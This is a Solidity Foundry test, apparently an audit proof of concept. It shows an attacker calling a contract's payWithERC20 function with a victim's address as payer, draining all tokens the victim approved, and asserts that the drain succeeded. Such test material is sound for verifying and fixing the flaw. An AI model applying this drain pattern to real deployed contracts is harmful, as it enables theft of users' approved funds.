// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 allowance = mockToken.allowance(victim, address(blueprint));
        uint256 amount = allowance == type(uint256).max ? mockToken.balanceOf(victim) : allowance;

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive drained funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
